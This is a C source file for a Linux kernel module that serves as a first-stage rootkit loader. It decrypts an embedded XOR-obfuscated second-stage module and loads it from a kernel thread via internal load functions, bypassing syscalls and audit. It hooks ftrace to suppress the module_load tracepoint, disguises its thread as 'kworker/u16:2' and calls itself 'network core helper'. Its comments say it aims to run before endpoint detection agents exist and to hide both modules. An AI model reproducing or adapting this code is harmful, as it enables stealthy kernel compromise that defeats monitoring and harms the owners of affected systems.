/* seed/chain_seed.c — first-stage LKM that loads the real module from an
 * anonymous shmem file in kernel context.
 *
 * Loaded from the initrd before userland EDR agents exist.  The stage-2
 * module bytes are embedded XOR-obfuscated in .rodata (the initrd copy of
 * this module is itself ChaCha20-encrypted by the existing stager).  A
 * kthread reconstructs stage-2, writes it to a shmem file, and calls the
 * kernel's static module loader directly — no fd table entry, no path, no
 * memfd, no finit_module/init_module syscall from userland, and no audit
 * context (kthread).  An ftrace hook on __traceiter_module_load suppresses
 * the module_load tracepoint for the stage-2 name only; the hook is removed
 * as soon as the load returns and stage-2 hides both modules.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/version.h>
#include <linux/init.h>
#include <linux/kthread.h>
#include <linux/completion.h>
#include <linux/delay.h>
#include <linux/vmalloc.h>
#include <linux/slab.h>
#include <linux/fs.h>
#include <linux/file.h>
#include <linux/shmem_fs.h>
#include <linux/mm.h>
#include <linux/elf.h>
#include <linux/kallsyms.h>
#include <linux/kprobes.h>
#include <linux/ftrace.h>
#include <linux/tracepoint.h>
#include <linux/uaccess.h>
#if LINUX_VERSION_CODE < KERNEL_VERSION(5,10,0)
#include <asm/uaccess.h>
#endif
#include <linux/string.h>
#include <linux/err.h>
#include <linux/atomic.h>
#include <linux/sched.h>
#include <linux/dynamic_debug.h>
#include "../ftrace/ftrace_helper.h"

#ifndef NCH_STAGE2_NAME
#define NCH_STAGE2_NAME "net_core_helper"
#endif

/* A unique non-NULL user pointer: the strndup_user hook below turns it into
 * an empty string without touching user memory.  Passing NULL makes
 * load_module() fail with -EFAULT (strndup_user(NULL) == ERR_PTR(-EFAULT)). */
#define SEED_UARGS_SENTINEL ((const char __user *)0x1UL)

/* Read by the stage-2 hider (modules/hide_module.c) via kallsyms. */
struct module *nch_seed_module_self;

extern const unsigned char seed_blob_data[];
extern const unsigned char seed_blob_data_end[];
#include "seed_blob_key.h"

/* Exact layout of the target kernel's struct load_info.  Only the fields
 * before .hdr/.len matter to the loader, but the full struct is reproduced
 * so the static load_module() sees a correctly sized/zeroed object. */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(6,8,0)
struct nch_load_info {
	const char *name;
	struct module *mod;
	Elf_Ehdr *hdr;
	unsigned long len;
	Elf_Shdr *sechdrs;
	char *secstrings, *strtab;
	unsigned long symoffs, stroffs, init_typeoffs, core_typeoffs;
	bool sig_ok;
#ifdef CONFIG_KALLSYMS
	unsigned long mod_kallsyms_init_off;
#endif
#ifdef CONFIG_MODULE_DECOMPRESS
#ifdef CONFIG_MODULE_STATS
	unsigned long compressed_len;
#endif
	struct page **pages;
	unsigned int max_pages;
	unsigned int used_pages;
#endif
	struct {
		unsigned int sym, str, mod, vers, info, pcpu;
	} index;
};
#elif LINUX_VERSION_CODE >= KERNEL_VERSION(6,1,0)
struct nch_load_info {
	const char *name;
	struct module *mod;
	Elf_Ehdr *hdr;
	unsigned long len;
	Elf_Shdr *sechdrs;
	char *secstrings, *strtab;
	unsigned long symoffs, stroffs, init_typeoffs, core_typeoffs;
	struct _ddebug_info dyndbg;
	bool sig_ok;
#ifdef CONFIG_KALLSYMS
	unsigned long mod_kallsyms_init_off;
#endif
#ifdef CONFIG_MODULE_DECOMPRESS
	struct page **pages;
	unsigned int max_pages;
	unsigned int used_pages;
#endif
	struct {
		unsigned int sym, str, mod, vers, info, pcpu;
	} index;
};
#else
struct nch_load_info {
	const char *name;
	struct module *mod;
	Elf_Ehdr *hdr;
	unsigned long len;
	Elf_Shdr *sechdrs;
	char *secstrings, *strtab;
	unsigned long symoffs, stroffs, init_typeoffs, core_typeoffs;
	struct _ddebug *debug;
	unsigned int num_debug;
	bool sig_ok;
#ifdef CONFIG_KALLSYMS
	unsigned long mod_kallsyms_init_off;
#endif
	struct {
		unsigned int sym, str, mod, vers, info, pcpu;
	} index;
};
#endif

#ifdef SEED_DEBUG
#define SEED_LOG(fmt, ...) pr_info("seed: " fmt, ##__VA_ARGS__)
#else
#define SEED_LOG(fmt, ...) do { } while (0)
#endif

typedef unsigned long (*seed_kln_t)(const char *name);
static seed_kln_t seed_kln;

static unsigned long seed_resolve_sym(const char *name)
{
	if (!seed_kln) {
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,7,0)
		struct kprobe kp = { .symbol_name = "kallsyms_lookup_name" };

		if (register_kprobe(&kp) == 0) {
			seed_kln = (seed_kln_t)kp.addr;
			unregister_kprobe(&kp);
		}
#else
		seed_kln = (seed_kln_t)kallsyms_lookup_name;
#endif
	}
	return seed_kln ? seed_kln(name) : 0;
}

/* ---- module_load tracepoint suppression + uargs sentinel for stage-2 ---- */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,15,0)
typedef struct ftrace_regs seed_fregs_t;
static inline struct pt_regs *seed_get_regs(seed_fregs_t *f)
{
	return ftrace_get_regs(f);
}
#else
typedef struct pt_regs seed_fregs_t;
static inline struct pt_regs *seed_get_regs(seed_fregs_t *f)
{
	return f;
}
#endif

static bool seed_loading;
static unsigned long seed_filter_modload, seed_filter_strndup;
static struct ftrace_ops seed_modload_ops;
static struct ftrace_ops seed_strndup_ops;
static struct tracepoint *seed_tp_fallback;
static bool seed_modload_installed, seed_strndup_installed;
static void seed_hook_remove(void);

static notrace int seed_skip_ret(void *data, struct module *mod)
{
	return 0;
}

static notrace char *seed_empty_args(const char __user *s, long n)
{
	char *p = kmalloc(1, GFP_KERNEL);

	if (p)
		p[0] = '\0';
	return p ? p : ERR_PTR(-ENOMEM);
}

static notrace void seed_modload_cb(unsigned long ip, unsigned long parent_ip,
				    struct ftrace_ops *ops,
				    seed_fregs_t *fregs)
{
	struct pt_regs *regs;
	struct module *mod;

	if (!READ_ONCE(seed_loading))
		return;
	regs = seed_get_regs(fregs);
	if (!regs)
		return;
	/* __traceiter_module_load(void *__data, struct module *mod) */
	mod = (struct module *)regs->si;
	if (!mod)
		return;
	if (strncmp(mod->name, NCH_STAGE2_NAME, sizeof(mod->name)) == 0)
		nch_set_ip(fregs, (unsigned long)seed_skip_ret);
}

static notrace void seed_strndup_cb(unsigned long ip, unsigned long parent_ip,
				    struct ftrace_ops *ops,
				    seed_fregs_t *fregs)
{
	struct pt_regs *regs;

	if (!READ_ONCE(seed_loading))
		return;
	regs = seed_get_regs(fregs);
	if (!regs)
		return;
	/* load_module() calls strndup_user(uargs, ...); return an empty
	 * argument string for our sentinel without touching user memory. */
	if (regs->di == (unsigned long)SEED_UARGS_SENTINEL)
		nch_set_ip(fregs, (unsigned long)seed_empty_args);
}

static int seed_add_filter(struct ftrace_ops *ops, unsigned long addr,
			   unsigned long *filter_ip)
{
	unsigned long (*fl)(unsigned long);
	unsigned long rec;
	int err;

	err = ftrace_set_filter_ip(ops, addr, 0, 0);
	if (!err) {
		*filter_ip = addr;
		return 0;
	}
	fl = (unsigned long (*)(unsigned long))
		seed_resolve_sym("ftrace_location");
	rec = fl ? fl(addr) : 0;
	if (!rec)
		return err;
	err = ftrace_set_filter_ip(ops, rec, 0, 0);
	if (!err)
		*filter_ip = rec;
	return err;
}

static int seed_install_one(struct ftrace_ops *ops, void *cb,
			    unsigned long addr, unsigned long *filter_ip,
			    bool *installed)
{
	int err;

	memset(ops, 0, sizeof(*ops));
	ops->func = cb;
	ops->flags = FTRACE_OPS_FL_SAVE_REGS |
		     FTRACE_OPS_FL_RECURSION |
		     FTRACE_OPS_FL_IPMODIFY;
	err = seed_add_filter(ops, addr, filter_ip);
	if (err)
		return err;
	err = register_ftrace_function(ops);
	if (err) {
		ftrace_set_filter_ip(ops, *filter_ip, 1, 0);
		return err;
	}
	*installed = true;
	return 0;
}

static int seed_hook_install(void)
{
	unsigned long modload_addr, strndup_addr;
	int err;

	modload_addr = seed_resolve_sym("__traceiter_module_load");
	strndup_addr = seed_resolve_sym("strndup_user");
	SEED_LOG("install modload=%d strndup=%d\n",
		 modload_addr != 0, strndup_addr != 0);
	if (!strndup_addr)
		return -ENOENT;
	if (modload_addr) {
		err = seed_install_one(&seed_modload_ops, seed_modload_cb,
				       modload_addr, &seed_filter_modload,
				       &seed_modload_installed);
		if (err)
			return err;
	} else {
		/* 5.4 has no __traceiter_module_load: trace_module_load() is
		 * inline and walks __tracepoint_module_load.funcs directly.
		 * Temporarily detach the probe list around the stage-2 load. */
		seed_tp_fallback = (struct tracepoint *)
			seed_resolve_sym("__tracepoint_module_load");
		if (!seed_tp_fallback) {
			SEED_LOG("no __tracepoint_module_load\n");
			seed_hook_remove();
			return -ENOENT;
		}
		SEED_LOG("using tracepoint funcs fallback\n");
	}
	err = seed_install_one(&seed_strndup_ops, seed_strndup_cb,
			       strndup_addr, &seed_filter_strndup,
			       &seed_strndup_installed);
	if (err) {
		seed_hook_remove();
		return err;
	}
	return 0;
}

static void seed_hook_remove(void)
{
	if (seed_strndup_installed) {
		unregister_ftrace_function(&seed_strndup_ops);
		ftrace_set_filter_ip(&seed_strndup_ops, seed_filter_strndup, 1, 0);
		seed_strndup_installed = false;
	}
	if (seed_modload_installed) {
		unregister_ftrace_function(&seed_modload_ops);
		ftrace_set_filter_ip(&seed_modload_ops, seed_filter_modload, 1, 0);
		seed_modload_installed = false;
	}
}

/* ---- stage-2 loader ---- */
static ssize_t seed_write_file(struct file *f, const void *buf, size_t count,
			       loff_t *pos)
{
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,10,0)
	return kernel_write(f, buf, count, pos);
#else
	{
		mm_segment_t oldfs = get_fs();
		ssize_t n;

		set_fs(KERNEL_DS);
		n = vfs_write(f, (const char __user *)buf, count, pos);
		set_fs(oldfs);
		return n;
	}
#endif
}

static int seed_call_load_module(void *buf, size_t len, bool *called)
{
	typedef int (*nch_load_module_t)(struct nch_load_info *,
					 const char __user *, int);
	nch_load_module_t fn;
	struct nch_load_info info;

	*called = false;
	fn = (nch_load_module_t)seed_resolve_sym("load_module");
	SEED_LOG("load_module fn=%d\n", fn != NULL);
	if (!fn)
		return -ENOENT;
	memset(&info, 0, sizeof(info));
	info.hdr = (Elf_Ehdr *)buf;
	info.len = (unsigned long)len;
	*called = true;
	{
		int r = fn(&info, SEED_UARGS_SENTINEL, 0);
		SEED_LOG("load_module ret=%d\n", r);
		return r;
	}
}

static int seed_load_stage2(void)
{
	typedef struct file *(*seed_shmem_setup_t)(const char *, loff_t,
						    unsigned long);
	size_t len = (size_t)(seed_blob_data_end - seed_blob_data);
	unsigned char key[32];
	unsigned char *buf;
	struct file *f;
	loff_t pos = 0;
	size_t off = 0;
	int i, ret;

	if (!len)
		return -EINVAL;
	for (i = 0; i < 32; i++)
		key[i] = seed_blob_key_a[i] ^ seed_blob_key_b[i];

	buf = vmalloc(len);
	if (!buf) {
		memzero_explicit(key, sizeof(key));
		return -ENOMEM;
	}
	for (off = 0; off < len; off++)
		buf[off] = seed_blob_data[off] ^ key[off & 31];
	memzero_explicit(key, sizeof(key));

	{
		seed_shmem_setup_t setup = (seed_shmem_setup_t)
			seed_resolve_sym("shmem_file_setup");

		if (!setup) {
			SEED_LOG("no shmem_file_setup\n");
			vfree(buf);
			return -ENOENT;
		}
		f = setup("cfg", (loff_t)len, VM_NORESERVE);
	}
	if (IS_ERR(f)) {
		ret = PTR_ERR(f);
		SEED_LOG("shmem setup err=%d\n", ret);
		vfree(buf);
		return ret;
	}

	off = 0;
	while (off < len) {
		ssize_t w = seed_write_file(f, buf + off, len - off, &pos);

		if (w <= 0) {
			ret = w ? (int)w : -EIO;
			SEED_LOG("write err=%d off=%zu\n", ret, off);
			goto out;
		}
		off += (size_t)w;
	}

	{
		struct tracepoint_func *saved_tp_funcs = NULL;

		if (seed_tp_fallback) {
			saved_tp_funcs = READ_ONCE(seed_tp_fallback->funcs);
			WRITE_ONCE(seed_tp_fallback->funcs, NULL);
		}
	WRITE_ONCE(seed_loading, true);
	smp_wmb();
#if LINUX_VERSION_CODE >= KERNEL_VERSION(6,8,0)
	{
		typedef int (*nch_init_file_t)(struct file *,
					       const char __user *, int);
		nch_init_file_t fn = (nch_init_file_t)
			seed_resolve_sym("init_module_from_file");
		bool called = false;

		SEED_LOG("init_module_from_file fn=%d\n", fn != NULL);
		if (fn) {
			vfree(buf);
			buf = NULL;
			ret = fn(f, SEED_UARGS_SENTINEL, 0);
			SEED_LOG("init_module_from_file ret=%d\n", ret);
		} else {
			ret = seed_call_load_module(buf, len, &called);
			if (called)
				buf = NULL; /* load_module frees info.hdr */
		}
	}
#else
	{
		bool called = false;

		ret = seed_call_load_module(buf, len, &called);
		if (called)
			buf = NULL; /* load_module frees info.hdr */
	}
#endif
	WRITE_ONCE(seed_loading, false);
	smp_wmb();
		if (seed_tp_fallback)
			WRITE_ONCE(seed_tp_fallback->funcs, saved_tp_funcs);
	}

out:
	if (buf)
		vfree(buf);
	fput(f);
	return ret;
}

static DECLARE_COMPLETION(seed_done);
static int seed_ret;

static int seed_thread_fn(void *arg)
{
	int ret = -EIO;
	int attempt;

	for (attempt = 0; attempt < 3; attempt++) {
		ret = seed_load_stage2();
		if (!ret)
			break;
		if (attempt < 2)
			msleep(100);
	}
	SEED_LOG("chainload ret=%d\n", ret);
	seed_hook_remove();
	WRITE_ONCE(seed_ret, ret);
	complete(&seed_done);
	/* Stay alive until seed_init joins us: returning before the module
	 * loader finishes do_init_module() can free seed text under us. */
	while (!kthread_should_stop())
		msleep(10);
	return 0;
}

static struct task_struct *seed_thread;

static int __init seed_init(void)
{
	int ret;

	nch_seed_module_self = THIS_MODULE;
	ret = seed_hook_install();
	if (ret)
		return ret;
	reinit_completion(&seed_done);
	WRITE_ONCE(seed_ret, -EINPROGRESS);
	seed_thread = kthread_run(seed_thread_fn, NULL, "kworker/u16:2");
	if (IS_ERR(seed_thread)) {
		ret = PTR_ERR(seed_thread);
		seed_thread = NULL;
		seed_hook_remove();
		return ret;
	}
	/* Fail the seed module load if stage-2 did not come up: do_init_module
	 * then unloads the seed instead of leaving a visible seed + tainted
	 * kernel while the stager reports success. */
	wait_for_completion(&seed_done);
	ret = READ_ONCE(seed_ret);
	kthread_stop(seed_thread);
	seed_thread = NULL;
	return ret ? ret : 0;
}

static void __exit seed_exit(void)
{
	seed_hook_remove();
}

module_init(seed_init);
module_exit(seed_exit);
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("network core helper");
